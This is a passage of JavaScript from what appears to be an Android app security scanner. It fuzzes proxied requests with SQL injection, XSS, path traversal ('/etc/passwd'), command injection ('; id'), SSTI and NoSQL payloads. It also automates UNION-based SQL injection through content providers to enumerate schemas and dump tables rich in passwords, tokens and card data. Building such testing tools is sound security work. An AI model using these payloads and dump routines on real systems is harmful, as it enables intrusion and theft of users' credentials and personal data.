              `Open the app and tap the "${fieldLabel}" input.`,
              `Type the payload: ${payload.value}`,
              `Submit the form (${submitCommand}).`,
              `Observe with: adb shell uiautomator dump --compressed /sdcard/window_dump.xml >/dev/null; cat /sdcard/window_dump.xml`,
              `Look for the ${payload.label} marker or sink error in the output.`,
            ],
            expected: payload.id.startsWith("xss")
              ? "The app screen contains the HELIOSCAN_XSS DOM marker."
              : "The payload reaches the sink and produces the expected error, marker, or callback.",
          },
        });
      }
    }
  }
  const booleanOracle = detectBooleanUiOracle(commands);
  if (booleanOracle) pushObservation(booleanOracle);
  return { fields: fields.length, commands, observations };
}


function proxyMutationInputs(record) {
  const inputs = [];
  let url;
  try { url = new URL(record.url); } catch { return inputs; }
  for (const name of [...url.searchParams.keys()]) {
    inputs.push({ location: "query", name, apply: (payload) => { const next = new URL(record.url); next.searchParams.set(name, payload); return { ...record, url: next.href }; } });
  }
  const contentType = String(record.request_headers?.["content-type"] || record.request_headers?.["Content-Type"] || "");
  if (/json/i.test(contentType) && record.request_body) {
    let data;
    try { data = JSON.parse(record.request_body); } catch { data = null; }
    if (data && typeof data === "object") {
      for (const [key, value] of Object.entries(data)) {
        if (value === null || typeof value === "object") continue;
        inputs.push({ location: "json", name: key, apply: (payload) => {
          const clone = JSON.parse(record.request_body);
          clone[key] = payload;
          return { ...record, request_body: JSON.stringify(clone), request_headers: { ...record.request_headers, "content-type": "application/json" } };
        } });
      }
    }
  }
  if (/x-www-form-urlencoded/i.test(contentType) && record.request_body) {
    const params = new URLSearchParams(record.request_body);
    for (const name of [...params.keys()]) {
      inputs.push({ location: "form", name, apply: (payload) => {
        const next = new URLSearchParams(record.request_body);
        next.set(name, payload);
        return { ...record, request_body: next.toString(), request_headers: { ...record.request_headers, "content-type": "application/x-www-form-urlencoded" } };
      } });
    }
  }
  for (const name of ["user-agent", "referer", "x-forwarded-for"]) {
    if (!record.request_headers?.[name]) continue;
    inputs.push({ location: "header", name, apply: (payload) => ({ ...record, request_headers: { ...record.request_headers, [name]: payload } }) });
  }
  const cookie = record.request_headers?.cookie || record.request_headers?.Cookie;
  if (cookie) {
    for (const part of String(cookie).split(";")) {
      const name = part.split("=")[0]?.trim();
      if (!name) continue;
      inputs.push({ location: "cookie", name, apply: (payload) => ({
        ...record,
        request_headers: { ...record.request_headers, cookie: String(cookie).split(";").map((item) => item.split("=")[0]?.trim() === name ? `${name}=${payload}` : item.trim()).join("; ") },
      }) });
    }
  }
  return inputs.slice(0, 8);
}

function proxyCurl(record) {
  const headers = Object.entries(record.request_headers || {})
    .filter(([name]) => !/^(host|content-length|connection|accept-encoding)$/i.test(name))
    .map(([name, value]) => ` -H '${name}: ${String(value).replace(/'/g, "'\\''")}'`)
    .join("");
  return `curl -i -X ${record.method || "GET"} '${record.url}'${headers}${record.request_body ? ` --data '${String(record.request_body).replace(/'/g, "'\\''")}'` : ""}`;
}

async function runProxyMutation(module) {
  const observations = [];
  const commands = [];
  const marker = "HELIOSCAN_PROXY_XSS";
  const payloads = [
    "'", "' OR '1'='1", "1' AND SLEEP(5)--", "' OR SLEEP(5)--",
    `<script>${marker}</script>`, "../../../../etc/passwd", "; id", "{{7331*3}}",
    '{"$ne":null}', '{"$gt":""}', '{"$regex":".*"}',
    '{"query":"{__schema{types{name}}}"}',
  ];
  const seeds = Array.isArray(module.proxy_seeds) ? module.proxy_seeds : [];
  const records = readMitmCapture()
    .filter((record) => record?.url && /^https?:/i.test(record.url))
    .filter((record) => !/collaborator|8899|helioscan-ssrf/i.test(record.url))
    // Never send mutation payloads to Google/Play, analytics, or other
    // third-party infrastructure. Only the app's own endpoints are in scope.
    .filter((record) => !isMitmNoiseRecord(record))
    .slice(-40);
  for (const seed of seeds.slice(0, 10)) {
    if (!seed?.url) continue;
    if (isMitmNoiseRecord({ url: seed.url })) continue;
    records.push({ method: seed.method || "GET", url: seed.url, request_headers: {}, request_body: "", response_body: "", status: null });
  }
  for (const record of records.slice(0, 14)) {
    const inputs = proxyMutationInputs(record);
    const requestObservation = {
      type: "proxy.request",
      method: record.method || "GET",
      url: record.url,
      status: record.status || null,
      inputs: inputs.map((input) => `${input.location}:${input.name}`),
      has_cookies: Boolean(record.request_headers?.cookie || record.request_headers?.Cookie),
      has_authorization: Boolean(record.request_headers?.authorization || record.request_headers?.Authorization),
      sensitive: inputs.filter((input) => /token|auth|session|cookie|password|secret|api.?key|credential/i.test(input.name)).map((input) => `${input.location}:${input.name}`),
      mutations: [],
      signal: false,
    };
    observations.push(requestObservation);
    for (const input of inputs) {
      for (const payload of payloads) {
        let mutated;
        try { mutated = input.apply(payload); } catch { continue; }
        let response;
        const requestStarted = Date.now();
        try {
          const headers = Object.fromEntries(Object.entries(mutated.request_headers || {}).filter(([name]) => !/^(host|content-length|connection|accept-encoding)$/i.test(name)));
          const controller = new AbortController();
          const timer = setTimeout(() => controller.abort(), 10000);
          const result = await fetch(mutated.url, {
            method: mutated.method || "GET",
            headers,
            body: ["GET", "HEAD"].includes(String(mutated.method || "GET").toUpperCase()) ? undefined : mutated.request_body || undefined,
            redirect: "manual",
            signal: controller.signal,
          });
          clearTimeout(timer);
          const text = await result.text().catch(() => "");
          response = { status: result.status, text, headers: Object.fromEntries(result.headers.entries()) };
        } catch { continue; }
        const body = String(response.text || "");
        const responseType = String(response.headers?.["content-type"] || "").toLowerCase();
        // A marker echoed in a JSON/protobuf error message is not reflected
        // XSS. Only HTML/JavaScript responses can render it in a browser.
        const reflectedHtml = body.includes(marker) && /text\/html|application\/xhtml|application\/javascript/i.test(responseType);
        const kindForLog = /SQLiteException|SQL syntax|unrecognized token|no such column|no such table|ORA-\d{5}|PostgreSQL|SQLSTATE/i.test(body) ? "sqli" : reflectedHtml ? "xss" : /root:x:0:0|127\.0\.0\.1\s+localhost/i.test(body) ? "traversal" : /uid=\d+\([^)]*\)\s+gid=/i.test(body) ? "command" : body.includes("21993") ? "ssti" : null;
        if (requestObservation.mutations.length < 60) requestObservation.mutations.push({ location: input.location, name: input.name, payload, status: response.status, signal: kindForLog });
        const elapsedMs = Date.now() - requestStarted;
        const sql = /SQLiteException|SQL syntax|unrecognized token|no such column|no such table|ORA-\d{5}|PostgreSQL|SQLSTATE/i.test(body);
        const xss = reflectedHtml;
        const traversal = /root:x:0:0|127\.0\.0\.1\s+localhost/i.test(body);
        const command = /uid=\d+\([^)]*\)\s+gid=/i.test(body);
        const ssti = body.includes("21993");
        const sqlTime = /(?:SLEEP|pg_sleep|WAITFOR\s+DELAY)\s*\(/i.test(String(payload || "")) && elapsedMs >= 3500;
        const graphql = /__schema|introspection/i.test(body) && /__schema|query/i.test(String(payload || ""));
        const nosqlError = /MongoError|MongoServerError|NoSQL/i.test(body)
          && !/Base64 decoding failed|INVALID_ARGUMENT/i.test(body);
        // A validation response that echoes a NoSQL operator is not a database
        // error. Keep it as a signal, but never mark it confirmed.
        const nosqlValidationEcho = /\$ne\b/.test(String(payload || ""))
          && /\$ne\b/.test(body)
          && /Base64 decoding failed|INVALID_ARGUMENT|Invalid value at/i.test(body);
        const nosqlOperator = /\$(?:gt|regex)\b/.test(String(payload || ""))
          && /\$(?:gt|regex)\b|Mongo|NoSQL|query/i.test(body);
        const nosql = nosqlError || nosqlValidationEcho || nosqlOperator;
        const kind = sqlTime ? "sqli" : sql ? "sqli" : xss ? "xss" : traversal ? "traversal" : command ? "command" : ssti ? "ssti" : graphql ? "graphql" : nosql ? "nosql" : null;
        if (!kind) continue;
        const curl = proxyCurl(mutated);
        const reason = sqlTime
          ? "A time-delay SQL payload increased response time. Confirm with a baseline and negative control before treating it as SQL injection."
          : kind === "sqli" ? "A mutated proxy request produced a database error."
            : kind === "xss" ? "A mutated proxy request reflected the XSS marker."
              : kind === "traversal" ? "A mutated proxy request returned local file content."
                : kind === "command" ? "A mutated proxy request produced shell command output."
                  : kind === "ssti" ? "A mutated proxy request evaluated the template expression."
                    : kind === "graphql" ? "The endpoint returned GraphQL introspection or schema output. Verify the authenticated scope before treating it as exposure."
                      : nosqlValidationEcho
                        ? `The endpoint rejected the mutated ${input.location}:${input.name} value as invalid Base64 and echoed the NoSQL operator. No database query executed; injection is not confirmed.`
                        : "A NoSQL engine error or operator reference was observed, but query execution still needs confirmation.";
        const observation = {
          type: "proxy",
          kind,
          status: ["nosql", "graphql", "sqli"].includes(kind) && (kind !== "sqli" || sqlTime) ? "needs_validation" : "confirmed",
          signal: true,
          field: `${record.method || "GET"} ${record.url} · ${input.location}:${input.name}`,
          payload,
          reason,
          evidence: `${response.status}\n${body.slice(0, 1200)}`,
          command: curl,
          commands: [{ label: "Replay mutated request", command: curl }],
          reproduction: {
            field: `${input.location}:${input.name}`,
            payload,
            steps: [`Send the mutated ${input.location} value in ${record.method || "GET"} ${record.url}.`, "Compare the response with the baseline.", `Replay: ${curl}`],
            expected: "The response contains the injection signal and the baseline does not.",
          },
          proof: { type: "http", code: curl },
        };
        observations.push(observation);
        commands.push({ id: `injection:proxy:${input.location}:${input.name}`, label: `Proxy mutate ${input.location}:${input.name}`, argv: ["shell", curl], exit_code: response.status, stdout: body.slice(0, 4000), stderr: "", injection: kind, phase: "observe" });
        break;
      }
    }
  }
  return { observations, commands };
}

const VALUABLE_COLUMN_RE = /(?:pass(?:word|wd|phrase)?|pwd|secret|token|api[_-]?key|apikey|credential|session|cookie|auth|email|e-?mail|user(?:name)?|login|account|pin|otp|ssn|address|phone|card|cvv|license|flag|private[_-]?key)/i;
const VALUABLE_TABLE_RE = /(?:user|account|credential|auth|login|token|session|customer|payment|card|order|profile|secret|key|vault|pin|message|note|contact)/i;
const LOW_VALUE_TABLE_RE = /^(?:android_metadata|sqlite_sequence|sqlite_stat\d|room_master_table|meta(?:data)?|metadata|config(?:uration)?|settings?|logs?|events?|cache|analytics)$/i;

function splitTopLevel(value) {
  const parts = [];
  let current = "";
  let depth = 0;
  let quote = null;
  for (const char of String(value || "")) {
    if (quote) {
      current += char;
      if (char === quote) quote = null;
      continue;
    }
    if (char === "'" || char === '"' || char === "`") {
      quote = char;
      current += char;
      continue;
    }
    if (char === "(") depth += 1;
    if (char === ")") depth = Math.max(0, depth - 1);
    if (char === "," && depth === 0) {
      parts.push(current.trim());
      current = "";
      continue;
    }
    current += char;
  }
  if (current.trim()) parts.push(current.trim());
  return parts;
}

function parseCreateColumns(sql) {
  const text = String(sql || "");
  const open = text.indexOf("(");
  const close = text.lastIndexOf(")");
  if (open < 0 || close <= open) return [];
  const columns = [];
  for (const part of splitTopLevel(text.slice(open + 1, close))) {
    const first = String(part || "").trim().split(/\s+/)[0].replace(/["'`[\]]/g, "");
    if (!first || /^(?:constraint|primary|foreign|unique|check)$/i.test(first)) continue;
    if (!/^[A-Za-z_][A-Za-z0-9_]*$/.test(first)) continue;
    if (!columns.includes(first)) columns.push(first);
  }
  return columns;
}

function parseSchemaTables(output) {
  const tables = new Map();
  for (const line of String(output || "").split(/\r?\n/)) {
    if (!/^Row:\s*\d+/i.test(line)) continue;
    const type = (line.match(/\btype=([A-Za-z0-9_]+)/i) || [])[1] || "table";
    if (type.toLowerCase() !== "table") continue;
    const name = (line.match(/\bname=([A-Za-z0-9_]+)/i) || [])[1] || null;
    if (!name || /^sqlite_/i.test(name) || LOW_VALUE_TABLE_RE.test(name)) continue;
    const sql = (line.match(/\bsql=(.*)$/i) || [])[1] || "";
    const existing = tables.get(name) || { name, sql: "", columns: [] };
    if (sql && !existing.sql) existing.sql = sql;
    for (const column of parseCreateColumns(sql)) {
      if (!existing.columns.includes(column)) existing.columns.push(column);
    }
    tables.set(name, existing);
  }
  return [...tables.values()];
}

function parseDataRows(output, columns = []) {
  const rows = [];
  const cols = columns.filter(Boolean);
  for (const line of String(output || "").split(/\r?\n/)) {
    if (!/^Row:\s*\d+/i.test(line)) continue;
    const body = line.replace(/^Row:\s*\d+\s*/i, "");
    const row = {};
    const positions = [];
    for (const col of cols) {
      const match = new RegExp(`(?:^|,\\s*)${col.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}=`, "i").exec(body);
      if (match) positions.push({ col, keyStart: match.index, valueStart: match.index + match[0].length });
    }
    positions.sort((a, b) => a.keyStart - b.keyStart);
    for (let index = 0; index < positions.length; index += 1) {
      const current = positions[index];
      const end = index + 1 < positions.length ? positions[index + 1].keyStart : body.length;
      let value = body.slice(current.valueStart, end);
      value = value.replace(/,\s*$/, "").trim();
      row[current.col] = value;
    }
    if (!positions.length) {
      const unparsed = body.trim();
      if (unparsed) row.value = unparsed;
    }
    rows.push(row);
  }
  return rows;
}

function providerParts(uri) {
  try {
    const parsed = new URL(String(uri || ""));
    return { authority: parsed.host, path: parsed.pathname.replace(/^\/+|\/+$/g, "") };
  } catch {
    return { authority: String(uri || ""), path: "" };
  }
}

function inferDatabaseName(uri) {
  const { authority } = providerParts(uri);
  const suffix = String(authority || "").split(".").filter(Boolean).pop();
  return suffix ? `${suffix}.db` : "application.db";
}

function providerWherePayload(argv) {
  const text = Array.isArray(argv) ? argv.join(" ") : String(argv || "");
  const match = text.match(/--where\s+(?:"((?:[^"\\]|\\.)*)"|'((?:[^'\\]|\\.)*)')/i);
  return match ? (match[1] ?? match[2] ?? "") : "";
}

function unionColumnCount(command) {
  const payload = providerWherePayload(command?.argv);
  const match = payload.match(/UNION\s+SELECT\s+([\s\S]+?)(?:--|$)/i);
  if (!match) return 0;
  return splitTopLevel(match[1]).length;
}

function unionPrefix(command) {
  const payload = providerWherePayload(command?.argv);
  const index = payload.search(/UNION\s+SELECT/i);
  if (index > 0) return payload.slice(0, index).trimEnd();
  return "1'";
}

function parseOrderedRowValues(output) {
  const rows = [];
  for (const line of String(output || "").split(/\r?\n/)) {
    if (!/^Row:\s*\d+/i.test(line)) continue;
    const body = line.replace(/^Row:\s*\d+\s*/i, "").trim();
    const markers = [...body.matchAll(/(?:^|,\s*)([A-Za-z_][A-Za-z0-9_]*)=/g)];
    const values = [];
    const fields = {};
    for (let index = 0; index < markers.length; index += 1) {
      const marker = markers[index];
      const start = marker.index + marker[0].length;
      const end = index + 1 < markers.length ? markers[index + 1].index : body.length;
      const value = body.slice(start, end).replace(/,\s*$/, "").trim();
      values.push(value);
      fields[marker[1]] = value;
    }
    if (!markers.length && body) values.push(body);
    rows.push({ body, values, fields });
  }
  return rows;
}

function sqlIdentifier(name) {
  return `"${String(name || "").replace(/"/g, '""')}"`;
}

function unionDumpPlan(columns, valueCount) {
  const names = (Array.isArray(columns) ? columns : []).filter(Boolean);
  const count = Math.max(1, Number(valueCount) || names.length || 1);
  if (!names.length) return null;
  // Some providers rewrite the first cursor column to an integer _id. Leave
  // that slot as NULL and put real data in the remaining columns so a row is
  // never lost to the rewrite.
  const offset = count >= 2 ? 1 : 0;
  const slots = Math.max(1, count - offset);
  const chunkSize = Math.max(1, Math.ceil(names.length / slots));
  const groups = [];
  for (let index = 0; index < slots; index += 1) {
    groups.push(names.slice(index * chunkSize, (index + 1) * chunkSize));
  }
  const expressions = [
    ...Array(offset).fill("NULL"),
    ...groups.map((group) => (group.length
      ? group.map((column) => `coalesce(${sqlIdentifier(column)},'')`).join(" || char(31) || ")
      : "NULL")),
  ];
  return { groups, expressions, offset };
}

function unionRowObject(row, plan, columns) {
  const values = [];
  for (let index = 0; index < plan.groups.length; index += 1) {
    const group = plan.groups[index];
    if (!group.length) continue;
    const parts = String(row.values[(plan.offset || 0) + index] ?? "").split("\u001f");
    for (let part = 0; part < group.length; part += 1) values.push(parts[part] ?? "");
  }
  const result = {};
  columns.forEach((column, index) => {
    result[column] = values[index] ?? "";
  });
  return result;
}

function tableNameFromCreateSql(sql) {
  const match = String(sql || "").match(/CREATE\s+TABLE\s+(?:IF\s+NOT\s+EXISTS\s+)?["'`\[]?([A-Za-z_][A-Za-z0-9_]*)["'`\]]?/i);
  return match ? match[1] : "";
}

function schemaRowsFromUnion(output, valueCount) {
  const rows = parseOrderedRowValues(output);
  return rows
    .map((row) => {
      const values = valueCount >= 2
        ? { name: row.values[0], sql: row.values[1] || "" }
        : (() => {
            const parts = String(row.values[0] || "").split("\u001f");
            return { name: parts[0] || "", sql: parts[1] || "" };
          })();
      // Some providers rewrite the first cursor column to an integer _id, so
      // the table name can be lost while the CREATE statement survives in the
      // next column. Recover the real name from the schema SQL.
      if (!/^[A-Za-z_][A-Za-z0-9_]*$/.test(String(values.name || "")) || /^\d+$/.test(String(values.name || ""))) {
        values.name = tableNameFromCreateSql(values.sql);
      }
      return values;
    })
    .filter((table) => table.name && !/^sqlite_/i.test(table.name) && !LOW_VALUE_TABLE_RE.test(table.name))
    .map((table) => ({ ...table, columns: parseCreateColumns(table.sql) }));
}

function parseCsvLine(line) {
  const values = [];
  let current = "";
  let quoted = false;
  const text = String(line || "");
  for (let index = 0; index < text.length; index += 1) {
    const character = text[index];
    if (quoted) {
      if (character === '"' && text[index + 1] === '"') {
        current += '"';
        index += 1;
      } else if (character === '"') {
        quoted = false;
      } else {
        current += character;
      }
    } else if (character === '"') {
      quoted = true;
    } else if (character === ",") {
      values.push(current);
      current = "";
    } else {
      current += character;
    }
  }
  values.push(current);
  return values;
}

function parseStorageDatabaseDumps(commands) {
  const dumps = [];
  const all = Array.isArray(commands) ? commands : [];
  const command = all.find((entry) => entry?.id === "storage_deep:databases");
  if (!command) return dumps;
  // The storage module uses run-as when the package is debuggable and a direct
  // root shell when adb root succeeded. The replay command must use the same
  // access path; hardcoding run-as made every replay fail with "package not
  // debuggable" on rooted non-debuggable builds.
  const listOutput = String(all.find((entry) => entry?.id === "storage_deep:list")?.stdout || "");
  const idOutput = String(all.find((entry) => entry?.id === "storage_deep:id")?.stdout || "");
  const directAccess = /ACCESS=direct/i.test(listOutput) || /uid=0\(root\)/i.test(idOutput);
  const text = `${command.stdout || ""}\n${command.stderr || ""}`;
  const packageName = (String(text).match(/\/data\/data\/([A-Za-z0-9._]+)/) || [])[1]
    || (String((command.argv || []).join(" ")).match(/\/data\/data\/([A-Za-z0-9._]+)/) || [])[1]
    || "package";
  let databasePath = "";
  let table = "";
  let header = null;
  let rows = [];
  const flush = () => {
    if (!databasePath || !table || !header?.length) return;
    const database = databasePath.split("/").filter(Boolean).pop() || "application.db";
    const sensitive = header.filter((column) => VALUABLE_COLUMN_RE.test(column));
    dumps.push({
      authority: null,
      database,
      path: databasePath,
      table,
      columns: header,
      sensitive_columns: sensitive,
      value_score: (VALUABLE_TABLE_RE.test(table) ? 3 : 0) + sensitive.length * 2 + 1,
      row_count: rows.length,
      rows: rows.slice(0, 50),
      schema: null,
      command: adbCommand(["shell", `${directAccess ? "" : `run-as ${packageName} `}sqlite3 ${databasePath} ${shellQuote(`select * from "${table}" limit 20;`)}`]),
      output: text.slice(0, 20000),
    });
  };
  for (const line of text.split(/\r?\n/)) {
    const databaseMatch = line.match(/^---\s+(\/data\/[^\s]+\.db)\s*$/);
    if (databaseMatch) {
      flush();
      databasePath = databaseMatch[1];
      table = "";
      header = null;
      rows = [];
      continue;
    }
    const tableMatch = line.match(/^###\s+(.+?)\s*$/);
    if (tableMatch) {
      flush();
      table = tableMatch[1];
      header = null;
      rows = [];
      continue;
    }
    if (!table || !line.trim()) continue;
    if (!header) {
      if (!line.includes(",")) continue;
      header = parseCsvLine(line).map((value) => value.trim()).filter(Boolean);
      continue;
    }
    if (header.length > 1 && !line.includes(",")) continue;
    const values = parseCsvLine(line);
    if (values.length !== header.length) continue;
    const row = {};
    header.forEach((column, index) => { row[column] = values[index]; });
    rows.push(row);
  }
  flush();
  return dumps;
}

async function dumpProviderTables(commands, module = null) {
  const dumps = [];
  const seen = new Set();
  const schemaSeeds = new Map();
  const addSeed = (key, value) => {
    const existing = schemaSeeds.get(key);
    if (!existing || (value.score || 0) > (existing.score || 0)) schemaSeeds.set(key, value);
  };
  for (const seed of commands) {
    if (!seed?.provider_uri) continue;
    const output = `${seed.stdout || ""}\n${seed.stderr || ""}`;
    if (!/sqlite_master|CREATE TABLE/i.test(output)) continue;
    const { authority } = providerParts(seed.provider_uri);
    const key = authority || seed.provider_uri;
    addSeed(key, {
      seed,
      score: output.includes("sql=CREATE TABLE") ? 2 : 1,
      mode: "projection",
    });
  }
  // A successful UNION probe proves the selection is injectable even when the
  // app ignores --projection. Follow it into sqlite_master and dump the rows.
  for (const seed of commands) {
    if (!seed?.provider_uri) continue;
    const columnCount = unionColumnCount(seed);
    if (!columnCount) continue;
    const output = `${seed.stdout || ""}\n${seed.stderr || ""}`;
    if (!/Row:\s*\d+/i.test(output)) continue;
    if (/SQLiteException|unrecognized token|no such (?:table|column)|No result found|Error:/i.test(output)) continue;
    const { authority } = providerParts(seed.provider_uri);
    const key = authority || seed.provider_uri;
    addSeed(key, {
      seed,
      score: 3,
      mode: "union",
      columnCount,
      prefix: unionPrefix(seed),
    });
  }
  // Static hints know the provider table and projection even if the runtime
  // schema query was blocked. Use them as a final seed.
  for (const hint of Array.isArray(module?.static_hints?.providers) ? module.static_hints.providers : []) {
    if (!hint?.authority || schemaSeeds.has(hint.authority)) continue;
    const seed = commands.find((command) => command?.provider_uri
      && providerParts(command.provider_uri).authority === hint.authority
      && /Row:\s*\d+/i.test(`${command.stdout || ""}\n${command.stderr || ""}`));
    if (!seed) continue;
    const sql = Array.isArray(hint.sql) ? hint.sql[0] : null;
    const columns = Array.isArray(sql?.columns) ? sql.columns : [];
    const table = sql?.table || null;
    if (!table || !columns.length) continue;
    addSeed(hint.authority, {
      seed,
      score: 1,
      mode: "union",
      columnCount: columns.length,
      prefix: unionPrefix(seed),
      hintTable: table,
      hintColumns: columns,
    });
  }

  for (const seedInfo of schemaSeeds.values()) {
    const { seed, mode, columnCount, prefix } = seedInfo;
    const output = `${seed.stdout || ""}\n${seed.stderr || ""}`;
    const { authority, path } = providerParts(seed.provider_uri);
    const database = inferDatabaseName(seed.provider_uri);
    let tables = /sqlite_master|CREATE TABLE/i.test(output) ? parseSchemaTables(output) : [];
    if (!tables.length && mode === "union" && columnCount > 0) {
      const schemaExpressions = columnCount >= 2
        ? ["name", "sql", ...Array(Math.max(0, columnCount - 2)).fill("NULL")].slice(0, columnCount)
        : [`name || char(31) || coalesce(sql,'')`];
      const where = `${prefix} UNION SELECT ${schemaExpressions.join(", ")} FROM sqlite_master WHERE type='table'--`;
      const executed = await executeSuiteCommand({
        id: `injection:schema:${authority || "provider"}`,
        label: `Enumerate ${database} schema through ${authority || "the provider"}`,
        argv: ["shell", `content query --uri ${shellQuote(seed.provider_uri)} --where ${shellQuote(where)}`],
        injection: "sqli",
        probe_id: seed.probe_id || `provider-dump:${authority || "provider"}`,
        phase: "payload",
        provider_uri: seed.provider_uri,
        max_output: 200000,
      });
      if (executed && !/SQLiteException|unrecognized token|no such (?:table|column)|No result found|Error:/i.test(`${executed.stdout || ""}\n${executed.stderr || ""}`)) {
        tables = schemaRowsFromUnion(executed.stdout, columnCount);
        if (tables.length) commands.push(executed);
      }
    }
    if (!tables.length && seedInfo.hintTable) {
      tables = [{ name: seedInfo.hintTable, sql: "", columns: seedInfo.hintColumns || [] }];
    }
    if (!tables.length) continue;
    const ranked = tables
      .map((table) => {
        const columns = table.columns?.length ? table.columns : (seedInfo.hintTable === table.name ? seedInfo.hintColumns : []);
        const sensitive = columns.filter((column) => VALUABLE_COLUMN_RE.test(column));
        const score = (VALUABLE_TABLE_RE.test(table.name) ? 3 : 0) + sensitive.length * 2 + (columns.length ? 1 : 0);
        return { ...table, columns, sensitive_columns: sensitive, value_score: score };
      })
      .filter((table) => table.columns.length)
      .sort((a, b) => b.value_score - a.value_score || a.name.localeCompare(b.name));
    for (const table of ranked.slice(0, 8)) {
      const key = `${authority || seed.provider_uri}|${table.name}`;
      if (seen.has(key)) continue;
      seen.add(key);
      const plan = mode === "union" ? unionDumpPlan(table.columns, columnCount || table.columns.length) : null;
      if (mode === "union" && !plan) continue;
      const commandSpec = mode === "union"
        ? {
            where: `${prefix} UNION SELECT ${plan.expressions.join(", ")} FROM ${sqlIdentifier(table.name)}--`,
          }
        : {
            projection: `* FROM ${table.name.replace(/[^A-Za-z0-9_]/g, "")} LIMIT 50--`,
          };
      const query = mode === "union"
        ? `content query --uri ${shellQuote(seed.provider_uri)} --where ${shellQuote(commandSpec.where)}`
        : `content query --uri ${shellQuote(seed.provider_uri)} --projection ${shellQuote(commandSpec.projection)}`;
      const executed = await executeSuiteCommand({
        id: `injection:dump:${authority || "provider"}:${table.name}`,
        label: `Dump ${database}/${table.name}${table.sensitive_columns.length ? ` (sensitive: ${table.sensitive_columns.join(", ")})` : ""}`,
        argv: ["shell", query],
        injection: "sqli",
        probe_id: seed.probe_id || `provider-dump:${authority || "provider"}`,
        phase: "payload",
        provider_uri: seed.provider_uri,
        max_output: 200000,
      });
      if (!executed) continue;
      if (/SQLiteException|unrecognized token|no such (?:table|column)|Error:/i.test(`${executed.stdout || ""}\n${executed.stderr || ""}`) && !/Row:\s*\d+/i.test(executed.stdout || "")) continue;
      const rows = mode === "union"
        ? parseOrderedRowValues(executed.stdout).map((row) => unionRowObject(row, plan, table.columns))
        : parseDataRows(executed.stdout, table.columns);
      executed.data = {
        authority,
        database,
        path,
        provider_uri: seed.provider_uri,
        table: table.name,
        columns: table.columns,
        sensitive_columns: table.sensitive_columns,
        value_score: table.value_score,
        row_count: rows.length,
        rows: rows.slice(0, 50),
        schema: table.sql,
        command: adbCommand(executed.argv),
        output: String(executed.stdout || "").slice(0, 20000),
      };
      dumps.push(executed);
    }
  }
  return dumps;
}

async function runInjectionModule(module, packageName, moduleLauncher) {
  ensureCollaborator();
  resetCollaboratorHits();
  try { fs.rmSync(MITM_CAPTURE, { force: true }); } catch { /* ignore */ }
  await startMitm().catch(() => null);
  await installMitmCa().catch(() => false);
  await setProxy(MITM_PORT).catch(() => null);
  const commands = [];
  for (const command of Array.isArray(module.commands) ? module.commands : []) {
    if (state.suiteCancel === state.suiteReviewId) break;
    const executed = await executeSuiteCommand(command);
    if (!executed) continue;
    executed.expect = command.expect || null;
    executed.injection = command.injection || null;
    executed.probe_id = command.probe_id || null;
    executed.phase = command.phase || null;
    commands.push(executed);
  }
  // When a provider projection leaked sqlite_master, follow the injection to
  // actual table rows instead of stopping at a schema error.
  commands.push(...await dumpProviderTables(commands, module));
  // Search and preview need to reach the lab API directly on the Docker host;
  // the emulator proxy is only for the earlier static probes and the later
  // proxy-mutation phase.
  await setProxy(null).catch(() => null);
  const ui = await runInjectionUi(module, packageName, moduleLauncher);
  commands.push(...ui.commands);
  await setProxy(MITM_PORT).catch(() => null);
  const proxy = await runProxyMutation(module).catch(() => ({ observations: [], commands: [] }));
  commands.push(...proxy.commands);
  // Remove harness-seeded provider rows only after the table dump has captured
  // them. Cleanup is internal so a delete failure cannot fail the injection
  // module after the probes have already produced evidence.
  for (const command of Array.isArray(module.cleanup_commands) ? module.cleanup_commands : []) {
    if (state.suiteCancel === state.suiteReviewId) break;
    const executed = await executeSuiteCommand(command);
    if (!executed) continue;
    executed.expect = command.expect || null;
    executed.injection = command.injection || null;
    executed.probe_id = command.probe_id || null;
    executed.phase = command.phase || null;
    executed.internal = true;
    commands.push(executed);
  }
  await stopMitm().catch(() => null);
  const evaluation = evaluateSuiteCommands(commands.filter((command) => !command.internal), module.expect || {});
  const hits = collaboratorHits.slice();
  let status = evaluation.status;
  let reason = evaluation.reason;
  const observation = ui.observations.find((item) => item.kind === "sqli" && item.signal && item.status === "confirmed")
    || ui.observations.find((item) => item.signal);
  const staticSql = commands.filter((command) => command.injection === "sqli");
  const staticSqlLeak = staticSql.some((command) => /sqlite_master|CREATE TABLE|Row:\s*\d+.*(?:name|id)=/i.test(String(command.stdout || "")));
  const staticSqlError = staticSql.some((command) => /SQLiteException|unrecognized token|syntax error/i.test(`${command.stderr || ""}\n${command.stdout || ""}`));
  // Boolean-blind provider evidence is a row-count differential between the
  // matching true and false payloads. The error probe in the same group must
  // not hide it, and the runner and API evaluators must agree on the verdict.
  const injectionRowCount = (command) => (String(`${command?.stdout || ""}\n${command?.stderr || ""}`).match(/\bRow:\s*\d+/g) || []).length;
  const blindDifferential = (() => {
    for (const [truthyId, falsyId] of [["sqli-blind-or-true", "sqli-blind-or-false"], ["sqli-blind-like-true", "sqli-blind-like-false"]]) {
      const truthy = commands.find((command) => new RegExp(`:${truthyId}$`).test(String(command.id || "")));
      const falsy = commands.find((command) => new RegExp(`:${falsyId}$`).test(String(command.id || "")));
      if (!truthy || !falsy) continue;
      const truthyRows = injectionRowCount(truthy);
      const falsyRows = injectionRowCount(falsy);
      if (truthyRows > falsyRows && truthyRows > 0) {
        return { truthy: truthyRows, falsy: falsyRows, truthyId, falsyId };
      }
    }
    return null;
  })();
  if (hits.length) {
    status = "confirmed";
    reason = `The app sent ${hits.length} request(s) to the controlled collaborator.`;
  } else if (blindDifferential) {
    status = "confirmed";
    reason = `Provider SQL injection confirmed: the true condition returned ${blindDifferential.truthy} row(s) and the matching false condition returned ${blindDifferential.falsy} row(s).`;
  } else if (observation) {
    status = observation.status;
    reason = observation.reason;
  } else if (staticSqlLeak) {
    status = "confirmed";
    reason = "Static-guided SQL probes returned provider rows or schema.";
  } else if (staticSqlError) {
    status = "needs_validation";
    reason = "Static-guided SQL probes produced a SQL error but no rows or schema were extracted.";
  } else if (ui.fields === 0) {
    const webviewDiscovery = ui.observations.find((item) => item?.type === "ui.webview_discovery");
    const assetCatalog = module?.static_hints?.asset_catalog;
    const catalogNote = [];
    if (Number(webviewDiscovery?.links || 0) > 0) catalogNote.push(`${webviewDiscovery.links} WebView link(s)`);
    if (Array.isArray(assetCatalog?.routes) && assetCatalog.routes.length) catalogNote.push(`${assetCatalog.routes.length} packaged route(s)`);
